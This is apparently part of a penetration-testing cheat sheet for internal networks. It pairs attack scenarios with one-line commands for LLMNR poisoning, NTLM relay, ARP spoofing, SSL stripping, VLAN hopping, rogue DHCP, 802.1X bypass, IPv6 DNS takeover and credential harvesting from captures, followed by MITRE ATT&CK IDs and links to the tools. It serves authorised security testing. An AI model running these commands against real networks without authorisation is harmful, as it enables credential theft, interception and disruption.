# offensive-network-attacks (continued - part 2)

```text
SCENARIO                              TECHNIQUE                    TOOL / COMMAND
------------------------------------  ---------------------------  ------------------------------------------------
Harvest creds passively               LLMNR/NBT-NS poisoning      responder -I eth0 -wrf
Creds captured, won't crack           NTLM relay                  ntlmrelayx -tf targets.txt -smb2support
MITM a specific host                  ARP spoof + sniff           bettercap: arp.spoof on + net.sniff on
Intercept HTTPS traffic               SSL strip + HSTS bypass     sslstrip+ / dns2proxy / bettercap http.proxy
Reach another VLAN                    DTP trunk negotiation       yersinia dtp -attack 1
Reach VLAN (DTP disabled)             Double tagging              scapy: Dot1Q(vlan=1)/Dot1Q(vlan=target)
Exhaust DHCP, become gateway          Starvation + rogue DHCP     dhcpstarv + dnsmasq rogue config
Bypass 802.1X (MAB fallback)          MAC spoofing                macchanger -m <auth_mac> eth0
Bypass 802.1X (physical)              Bridge insertion             ip link add br0 type bridge
IPv6 DNS takeover + relay             SLAAC/DHCPv6 poisoning      mitm6 -d domain + ntlmrelayx -6
Passive recon only                    Traffic sniffing             tcpdump -i eth0 -w capture.pcap
Extract creds from capture            Credential extraction        PCredz -f capture.pcap / net-creds
Disrupt STP topology                  STP root bridge attack       yersinia stp -attack 4
Poison from Windows foothold          Windows-native poisoning     Inveigh -LLMNR Y -NBNS Y
```

MITRE ATT&CK references:

- T1557 -- Adversary-in-the-Middle
- T1557.001 -- LLMNR/NBT-NS Poisoning and SMB Relay
- T1557.002 -- ARP Cache Poisoning
- T1557.003 -- DHCP Spoofing
- T1040 -- Network Sniffing
- T1599 -- Network Boundary Bridging

---

## Key References

- Bettercap documentation: https://www.bettercap.org/modules/
- Responder: https://github.com/lgandx/Responder
- mitm6: https://github.com/dirkjanm/mitm6
- Impacket (ntlmrelayx): https://github.com/fortra/impacket
- Ettercap: https://www.ettercap-project.org/
- Yersinia: https://github.com/tomac/yersinia
- THC-IPV6: https://github.com/vanhauser-thc/thc-ipv6
- Inveigh: https://github.com/Kevin-Robertson/Inveigh
- Scapy: https://scapy.readthedocs.io/
- PCredz: https://github.com/lgandx/PCredz
- Singularity (DNS rebinding): https://github.com/nccgroup/singularity
- The Hacker Recipes -- NTLM relay: https://www.thehacker.recipes/ad/movement/ntlm/relay
- MITRE ATT&CK T1557: https://attack.mitre.org/techniques/T1557/
- MITRE ATT&CK T1040: https://attack.mitre.org/techniques/T1040/
